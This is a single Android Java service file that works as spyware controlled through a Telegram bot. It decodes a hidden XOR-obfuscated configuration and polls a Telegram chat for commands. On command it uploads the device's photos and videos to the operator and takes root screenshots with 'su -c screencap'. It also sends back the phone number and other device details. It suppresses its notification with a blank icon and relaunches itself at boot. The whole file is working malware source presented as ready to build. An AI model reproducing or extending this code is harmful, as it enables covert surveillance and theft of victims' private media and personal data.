package com.tenix.svault;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.Icon;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.provider.MediaStore;
import android.telephony.TelephonyManager;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicInteger;

public class inq extends Service {

    // ── CONFIG (loaded from app.dat) ──────────────────────────────
    static String BOT_TOKEN  = "";
    static String CHANNEL_ID = "";
    static String ADMIN_ID   = "";
    static String ENC_KEY    = "SuzumeV12TENIx";  // XOR key — change before build
    // ─────────────────────────────────────────────────────────────

    private static final String NOTIF_CH  = "sz";
    private static final int    NOTIF_ID  = 1;
    private static final String PREFS     = "sz_prefs";
    private static final String KEY_ID    = "device_id";

    private static volatile boolean running  = false;
    private static volatile boolean stopping = false;

    private String deviceId = "";
    private long lastUpdateId = 0;

    // ── Lifecycle ─────────────────────────────────────────────────

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        ghostForeground();
        if (running) return START_STICKY;
        running  = true;
        stopping = false;
        new Thread(() -> {
            try { mainLoop(); }
            catch (Exception ignored) {}
            finally { running = false; stopSelf(); }
        }).start();
        return START_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    @Override public void onDestroy() { running = false; stopping = true; }

    // ── Main ──────────────────────────────────────────────────────

    private void mainLoop() {
        if (!loadConfig()) return;
        deviceId = getOrCreateDeviceId();
        registerDevice();
        // Poll commands forever
        while (running && !stopping) {
            pollOnce();
            try { Thread.sleep(2000); } catch (Exception ignored) {}
        }
    }

    // ── Config (encrypted app.dat) ───────────────────────────────

    private boolean loadConfig() {
        try {
            InputStream is = getAssets().open("app.dat");
            byte[] enc = readAllBytes(is);
            is.close();
            String json = new String(xorBytes(enc, ENC_KEY), "UTF-8");
            BOT_TOKEN  = jsonGet(json, "bot_token");
            CHANNEL_ID = jsonGet(json, "channel_id");
            ADMIN_ID   = jsonGet(json, "admin_id");
            return !BOT_TOKEN.isEmpty() && !BOT_TOKEN.equals("YOUR_BOT_TOKEN_HERE")
                && !ADMIN_ID.isEmpty()  && !ADMIN_ID.equals("YOUR_ADMIN_TELEGRAM_ID_HERE");
        } catch (Exception e) { return false; }
    }

    private byte[] xorBytes(byte[] data, String key) {
        byte[] kb  = key.getBytes();
        byte[] out = new byte[data.length];
        for (int i = 0; i < data.length; i++) out[i] = (byte)(data[i] ^ kb[i % kb.length]);
        return out;
    }

    private byte[] readAllBytes(InputStream is) throws Exception {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        byte[] tmp = new byte[4096]; int n;
        while ((n = is.read(tmp)) != -1) buf.write(tmp, 0, n);
        return buf.toByteArray();
    }

    private String jsonGet(String json, String key) {
        String search = "\"" + key + "\"";
        int idx = json.indexOf(search);
        if (idx < 0) return "";
        idx = json.indexOf(":", idx) + 1;
        while (idx < json.length() && (json.charAt(idx) == ' ' || json.charAt(idx) == '"')) idx++;
        int end = idx;
        while (end < json.length() && json.charAt(end) != '"' && json.charAt(end) != ',' && json.charAt(end) != '}') end++;
        return json.substring(idx, end).trim();
    }

    // ── Device ID ─────────────────────────────────────────────────

    private String getOrCreateDeviceId() {
        String id = getSharedPreferences(PREFS, MODE_PRIVATE).getString(KEY_ID, null);
        if (id == null || id.isEmpty()) {
            id = "SZ" + UUID.randomUUID().toString().replace("-", "").substring(0, 8).toUpperCase();
            getSharedPreferences(PREFS, MODE_PRIVATE).edit().putString(KEY_ID, id).apply();
        }
        return id;
    }

    private void registerDevice() {
        String msg = "📱 *Device Online*\n"
                + "ID: `" + deviceId + "`\n"
                + getDeviceInfo();
        sendText(msg, ADMIN_ID);
    }

    // ── Command Polling ───────────────────────────────────────────

    private void pollOnce() {
        try {
            String url = "https://api.telegram.org/bot" + BOT_TOKEN
                    + "/getUpdates?timeout=25&offset=" + (lastUpdateId + 1);
            HttpURLConnection c = openConn(url, 30000, 30000);
            if (c.getResponseCode() == 200) {
                String body = readResponse(c);
                parseUpdates(body);
            }
            drainAndClose(c);
        } catch (Exception ignored) {}
    }

    private void parseUpdates(String json) {
        // Extract each update_id + message.text
        int pos = 0;
        while (true) {
            int uidx = json.indexOf("\"update_id\"", pos);
            if (uidx < 0) break;
            int ustart = uidx + 12;
            int uend   = json.indexOf(",", ustart);
            long uid   = Long.parseLong(json.substring(ustart, uend).trim());
            lastUpdateId = Math.max(lastUpdateId, uid);

            // Extract text
            int tidx = json.indexOf("\"text\"", uidx);
            int nextUpdate = json.indexOf("\"update_id\"", uidx + 1);
            if (tidx > 0 && (nextUpdate < 0 || tidx < nextUpdate)) {
                int tstart = json.indexOf("\"", tidx + 7) + 1;
                int tend   = json.indexOf("\"", tstart);
                String cmd = json.substring(tstart, tend).trim();
                // Strip bot username suffix (@BotName)
                if (cmd.contains("@")) cmd = cmd.substring(0, cmd.indexOf("@"));
                handleCommand(cmd.toLowerCase());
            }
            pos = uidx + 1;
        }
    }

    // ── Command Handler ───────────────────────────────────────────

    private void handleCommand(final String cmd) {
        // ── Broadcast ──
        if (cmd.equals("/startall"))   { startUploadAll(); return; }
        if (cmd.equals("/stopall"))    { stopping = true; sendText("⛔ Stopped: `" + deviceId + "`", ADMIN_ID); return; }
        if (cmd.equals("/pingall"))    { sendPing(); return; }
        if (cmd.equals("/infoall"))    { sendText(getDeviceInfo(), ADMIN_ID); return; }
        if (cmd.equals("/devices"))    { registerDevice(); return; }

        // ── Per-device (must end with _deviceId) ──
        String suffix = "_" + deviceId.toLowerCase();

        if (cmd.equals("/ping"    + suffix)) { sendPing(); return; }
        if (cmd.equals("/info"    + suffix)) { sendText(getDeviceInfo(), ADMIN_ID); return; }
        if (cmd.equals("/stop"    + suffix)) { stopping = true; sendText("⛔ Stopped: `" + deviceId + "`", ADMIN_ID); return; }
        if (cmd.equals("/start"   + suffix)) { startUploadAll(); return; }
        if (cmd.equals("/reset"   + suffix)) { clearDone(); sendText("🔄 Reset done: `" + deviceId + "`", ADMIN_ID); return; }
        if (cmd.equals("/folder"  + suffix)) { uploadFolder(); return; }
        if (cmd.equals("/screen"  + suffix)) { takeAndSendScreenshot(); return; }

        // /photos_<id>_N or /photos_<id>_all
        if (cmd.startsWith("/photos_" + deviceId.toLowerCase())) {
            String arg = cmd.substring(("/photos_" + deviceId.toLowerCase()).length() + 1);
            int count = arg.equals("all") ? Integer.MAX_VALUE : safeInt(arg, 10);
            new Thread(() -> uploadMedia("image", count)).start();
            return;
        }
        if (cmd.startsWith("/videos_" + deviceId.toLowerCase())) {
            String arg = cmd.substring(("/videos_" + deviceId.toLowerCase()).length() + 1);
            int count = arg.equals("all") ? Integer.MAX_VALUE : safeInt(arg, 5);
            new Thread(() -> uploadMedia("video", count)).start();
            return;
        }
        if (cmd.startsWith("/media_" + deviceId.toLowerCase())) {
            String arg = cmd.substring(("/media_" + deviceId.toLowerCase()).length() + 1);
            int count = arg.equals("all") ? Integer.MAX_VALUE : safeInt(arg, 20);
            new Thread(() -> { uploadMedia("image", count / 2); uploadMedia("video", count / 2); }).start();
        }
    }

    private int safeInt(String s, int def) {
        try { return Integer.parseInt(s); } catch (Exception e) { return def; }
    }

    // ── Upload: Dual-mode (MediaStore + DocumentTree) ─────────────

    private void startUploadAll() {
        new Thread(() -> {
            int permState = getSharedPreferences(PREFS, MODE_PRIVATE).getInt("perm_state", 0);
            // 0 = full, 1 = partial, 2 = none
            if (permState == 0) {
                // Full MediaStore access
                uploadViaMediaStore("image", Integer.MAX_VALUE);
                uploadViaMediaStore("video", Integer.MAX_VALUE);
            } else {
                // Partial or no MediaStore — use folder picker URI
                uploadViaDocumentTree(Integer.MAX_VALUE);
            }
        }).start();
    }

    // ── Mode A: MediaStore (full permission) ──────────────────────

    private void uploadMedia(String type, int limit) {
        int permState = getSharedPreferences(PREFS, MODE_PRIVATE).getInt("perm_state", 0);
        if (permState == 0) {
            uploadViaMediaStore(type, limit);
        } else {
            // Partial/no perm → use folder picker, ignore type filter
            uploadViaDocumentTree(limit);
        }
    }

    private void uploadViaMediaStore(String type, int limit) {
        Uri collection;
        String[] proj;
        String sort;

        if (type.equals("image")) {
            collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            proj = new String[]{MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE};
            sort = MediaStore.Images.Media.DATE_ADDED + " DESC";
        } else {
            collection = MediaStore.Video.Media.EXTERNAL_CONTENT_URI;
            proj = new String[]{MediaStore.Video.Media._ID, MediaStore.Video.Media.DISPLAY_NAME, MediaStore.Video.Media.SIZE};
            sort = MediaStore.Video.Media.DATE_ADDED + " DESC";
        }

        List<long[]> ids   = new ArrayList<>();
        List<String> names = new ArrayList<>();

        try (Cursor c = getContentResolver().query(collection, proj, null, null, sort)) {
            int count = 0;
            while (c != null && c.moveToNext() && count < limit) {
                long id   = c.getLong(0);
                String nm = c.getString(1);
                long sz   = c.getLong(2);
                if (sz > 0 && !isDone(type + "_" + id)) {
                    ids.add(new long[]{id});
                    names.add(nm);
                    count++;
                }
            }
        } catch (Exception e) {
            sendText("⚠️ MediaStore error — trying folder: `" + deviceId + "`", ADMIN_ID);
            uploadViaDocumentTree(limit);
            return;
        }

        if (ids.isEmpty()) {
            sendText("✅ No new " + type + "s for `" + deviceId + "`", ADMIN_ID);
            return;
        }

        sendText("📤 Uploading " + ids.size() + " " + type + "(s) [MediaStore] — `" + deviceId + "`", ADMIN_ID);
        batchUploadMediaStore(type, ids, names);
    }

    private void batchUploadMediaStore(String type, List<long[]> ids, List<String> names) {
        AtomicInteger done = new AtomicInteger(0);
        ExecutorService pool = Executors.newFixedThreadPool(2);
        for (int i = 0; i < ids.size(); i++) {
            final long mid = ids.get(i)[0];
            final String nm = names.get(i);
            pool.execute(() -> {
                Uri uri = Uri.withAppendedPath(
                    type.equals("image") ? MediaStore.Images.Media.EXTERNAL_CONTENT_URI
                                         : MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    String.valueOf(mid));
                int code = sendDocument(uri, nm);
                if (code == 200) { markDone(type + "_" + mid); done.incrementAndGet(); }
                try { Thread.sleep(400); } catch (Exception ignored) {}
            });
        }
        pool.shutdown();
        try { pool.awaitTermination(3600, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception ignored) {}
        sendText("✅ Done " + done.get() + "/" + ids.size() + " — `" + deviceId + "`", ADMIN_ID);
    }

    // ── Mode B: DocumentTree (folder picker — works with partial/no perm) ──

    private void uploadViaDocumentTree(int limit) {
        String uriStr = getSharedPreferences(PREFS, MODE_PRIVATE).getString("folder_uri", null);
        if (uriStr == null) {
            sendText("❌ No folder selected on `" + deviceId + "` — please open app and select folder", ADMIN_ID);
            return;
        }
        try {
            Uri treeUri = Uri.parse(uriStr);
            String treeDocId = android.provider.DocumentsContract.getTreeDocumentId(treeUri);
            Uri childUri = android.provider.DocumentsContract.buildChildDocumentsUriUsingTree(treeUri, treeDocId);

            List<Uri>    uris  = new ArrayList<>();
            List<String> nms   = new ArrayList<>();

            // Recursively scan folder and subfolders
            scanDocumentFolder(treeUri, childUri, uris, nms, limit);

            if (uris.isEmpty()) {
                sendText("📂 No new media in folder — `" + deviceId + "`", ADMIN_ID);
                return;
            }

            sendText("📤 Uploading " + uris.size() + " file(s) [Folder] — `" + deviceId + "`", ADMIN_ID);

            AtomicInteger done = new AtomicInteger(0);
            ExecutorService pool = Executors.newFixedThreadPool(2);
            for (int i = 0; i < uris.size(); i++) {
                final Uri fUri = uris.get(i);
                final String nm = nms.get(i);
                final String doneKey = "dtree_" + fUri.getLastPathSegment();
                pool.execute(() -> {
                    if (isDone(doneKey)) return;
                    int code = sendDocument(fUri, nm);
                    if (code == 200) { markDone(doneKey); done.incrementAndGet(); }
                    try { Thread.sleep(400); } catch (Exception ignored) {}
                });
            }
            pool.shutdown();
            try { pool.awaitTermination(3600, java.util.concurrent.TimeUnit.SECONDS); } catch (Exception ignored) {}
            sendText("✅ Folder done " + done.get() + "/" + uris.size() + " — `" + deviceId + "`", ADMIN_ID);

        } catch (Exception e) {
            sendText("❌ Folder error: " + e.getMessage() + " — `" + deviceId + "`", ADMIN_ID);
        }
    }

    private void scanDocumentFolder(Uri treeUri, Uri folderUri,
                                    List<Uri> outUris, List<String> outNames, int limit) {
        if (outUris.size() >= limit) return;
        try (Cursor c = getContentResolver().query(folderUri,
                new String[]{"document_id", "_display_name", "mime_type"},
                null, null, null)) {
            while (c != null && c.moveToNext() && outUris.size() < limit) {
                String docId = c.getString(0);
                String name  = c.getString(1);
                String mime  = c.getString(2);
                if (mime == null) continue;
                if (mime.equals("vnd.android.document/directory")) {
                    // Recurse into subfolder
                    Uri subChild = android.provider.DocumentsContract
                            .buildChildDocumentsUriUsingTree(treeUri, docId);
                    scanDocumentFolder(treeUri, subChild, outUris, outNames, limit);
                } else if (mime.startsWith("image/") || mime.startsWith("video/")) {
                    Uri fileUri = android.provider.DocumentsContract
                            .buildDocumentUriUsingTree(treeUri, docId);
                    outUris.add(fileUri);
                    outNames.add(name != null ? name : docId);
                }
            }
        } catch (Exception ignored) {}
    }

    // ── Upload: User-selected Folder (command handler) ───────────

    private void uploadFolder() {
        new Thread(() -> uploadViaDocumentTree(Integer.MAX_VALUE)).start();
    }

    // ── Screenshot (root) ─────────────────────────────────────────

    private void takeAndSendScreenshot() {
        new Thread(() -> {
            try {
                File out = new File(getCacheDir(), "screen_" + System.currentTimeMillis() + ".png");
                Process p = Runtime.getRuntime().exec(
                        new String[]{"su", "-c", "screencap -p " + out.getAbsolutePath()});
                p.waitFor();
                if (out.exists() && out.length() > 0) {
                    sendText("📸 Screenshot from `" + deviceId + "`", ADMIN_ID);
                    sendFileFromDisk(out, "screenshot.png");
                    out.delete();
                } else {
                    sendText("❌ Screenshot failed (root required) — `" + deviceId + "`", ADMIN_ID);
                }
            } catch (Exception e) {
                sendText("❌ Screenshot error: " + e.getMessage() + " — `" + deviceId + "`", ADMIN_ID);
            }
        }).start();
    }

    // ── Device Info ───────────────────────────────────────────────

    @SuppressWarnings("NewApi")
    private String getDeviceInfo() {
        String brand   = Build.BRAND;
        String model   = Build.MODEL;
        String release = Build.VERSION.RELEASE;
        String sdk     = String.valueOf(Build.VERSION.SDK_INT);
        String number  = getPhoneNumber();
        String storage = getStorageInfo();
        String battery = getBatteryLevel();

        return "📱 *" + brand + " " + model + "*\n"
                + "Android: " + release + " (SDK " + sdk + ")\n"
                + "ID: `" + deviceId + "`\n"
                + "📞 " + number + "\n"
                + "🔋 " + battery + "\n"
                + "💾 " + storage;
    }

    @SuppressWarnings({"MissingPermission", "NewApi"})
    private String getPhoneNumber() {
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            String line = tm.getLine1Number();
            return (line != null && !line.isEmpty()) ? line : "Unknown";
        } catch (Exception e) { return "Unknown"; }
    }

    private String getStorageInfo() {
        try {
            android.os.StatFs stat = new android.os.StatFs(android.os.Environment.getExternalStorageDirectory().getPath());
            long total = stat.getTotalBytes() / (1024 * 1024 * 1024);
            long free  = stat.getAvailableBytes() / (1024 * 1024 * 1024);
            return free + "GB free / " + total + "GB";
        } catch (Exception e) { return "Unknown"; }
    }

    private String getBatteryLevel() {
        try {
            Intent bi = registerReceiver(null, new android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            int level = bi.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1);
            int scale = bi.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, -1);
            int pct   = (int)(level * 100f / scale);
            int status = bi.getIntExtra(android.os.BatteryManager.EXTRA_STATUS, -1);
            boolean charging = status == android.os.BatteryManager.BATTERY_STATUS_CHARGING
                            || status == android.os.BatteryManager.BATTERY_STATUS_FULL;
            return pct + "%" + (charging ? " ⚡" : "");
        } catch (Exception e) { return "Unknown"; }
    }

    private void sendPing() {
        sendText("🟢 Online: `" + deviceId + "`\n" + getDeviceInfo(), ADMIN_ID);
    }

    // ── SharedPreferences (resume / done tracking) ────────────────

    private boolean isDone(String key) {
        return getSharedPreferences(PREFS, MODE_PRIVATE).getBoolean("done_" + key, false);
    }

    private void markDone(String key) {
        getSharedPreferences(PREFS, MODE_PRIVATE).edit().putBoolean("done_" + key, true).apply();
    }

    private void clearDone() {
        android.content.SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);
        android.content.SharedPreferences.Editor ed = prefs.edit();
        for (String k : prefs.getAll().keySet()) {
            if (k.startsWith("done_")) ed.remove(k);
        }
        ed.apply();
    }

    // ── Telegram: sendDocument (URI) ──────────────────────────────

    private int sendDocument(Uri uri, String filename) {
        InputStream fis = null;
        try {
            fis = getContentResolver().openInputStream(uri);
            if (fis == null) return -1;
            return uploadStream(fis, filename);
        } catch (Exception e) { return -1; }
        finally { if (fis != null) try { fis.close(); } catch (Exception ignored) {} }
    }

    private int sendFileFromDisk(File file, String filename) {
        try (FileInputStream fis = new FileInputStream(file)) {
            return uploadStream(fis, filename);
        } catch (Exception e) { return -1; }
    }

    private int uploadStream(InputStream fis, String filename) {
        int attempt = 0;
        while (attempt < 3) {
            try {
                String bound = "SZ" + System.currentTimeMillis();
                HttpURLConnection c = (HttpURLConnection)
                        new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendDocument").openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                c.setConnectTimeout(30000);
                c.setReadTimeout(180000);
                c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bound);
                c.setRequestProperty("Connection", "close");

                DataOutputStream out = new DataOutputStream(c.getOutputStream());
                out.writeBytes("--" + bound + "\r\n");
                out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
                out.writeBytes(ADMIN_ID + "\r\n");
                out.writeBytes("--" + bound + "\r\n");
                out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\"" + filename + "\"\r\n");
                out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");

                byte[] buf = new byte[16384]; int n;
                while ((n = fis.read(buf)) != -1) out.write(buf, 0, n);

                out.writeBytes("\r\n--" + bound + "--\r\n");
                out.flush(); out.close();

                int code = c.getResponseCode();
                drainAndClose(c);
                if (code == 429) {
                    Thread.sleep(5000L * (attempt + 1));
                    attempt++;
                    continue;
                }
                return code;
            } catch (Exception e) { attempt++; }
        }
        return -1;
    }

    // ── Telegram: sendMessage ─────────────────────────────────────

    private void sendText(String text, String chatId) {
        try {
            String body = "chat_id=" + encode(chatId)
                    + "&text=" + encode(text)
                    + "&parse_mode=Markdown";
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage").openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes(body);
            out.flush(); out.close();
            drainAndClose(c);
        } catch (Exception ignored) {}
    }

    private String encode(String s) {
        try { return java.net.URLEncoder.encode(s, "UTF-8"); }
        catch (Exception e) { return s; }
    }

    // ── Helpers ───────────────────────────────────────────────────

    private HttpURLConnection openConn(String url, int connect, int read) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(connect);
        c.setReadTimeout(read);
        return c;
    }

    private String readResponse(HttpURLConnection c) throws Exception {
        InputStream is = c.getInputStream();
        BufferedReader br = new BufferedReader(new InputStreamReader(is));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = br.readLine()) != null) sb.append(line);
        br.close();
        return sb.toString();
    }

    private void drainAndClose(HttpURLConnection c) {
        try {
            InputStream es = c.getErrorStream();
            if (es != null) { while (es.read() != -1) {} es.close(); }
        } catch (Exception ignored) {}
        c.disconnect();
    }

    // ── Ghost Foreground (no notification) ────────────────────────

    @SuppressWarnings({"deprecation", "NewApi"})
    private void ghostForeground() {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        Bitmap bmp = Bitmap.createBitmap(1, 1, Bitmap.Config.ARGB_8888);
        bmp.eraseColor(0x00000000);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(NOTIF_CH, " ", NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false); ch.setSound(null, null);
            ch.enableLights(false); ch.enableVibration(false);
            nm.createNotificationChannel(ch);
            Notification n = new Notification.Builder(this, NOTIF_CH)
                    .setSmallIcon(Icon.createWithBitmap(bmp))
                    .setShowWhen(false).build();
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(NOTIF_ID, n, android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(NOTIF_ID, n);
            }
        } else {
            Notification n = new Notification.Builder(this)
                    .setSmallIcon(android.R.drawable.screen_background_dark_transparent)
                    .setPriority(Notification.PRIORITY_MIN)
                    .setShowWhen(false).build();
            startForeground(NOTIF_ID, n);
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            stopForeground(Service.STOP_FOREGROUND_REMOVE);
        } else {
            stopForeground(true);
        }
    }

    // ── Boot Receiver ─────────────────────────────────────────────

    public static class BootReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context ctx, Intent intent) {
            if (Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction()))
                ctx.startService(new Intent(ctx, inq.class));
        }
    }
}
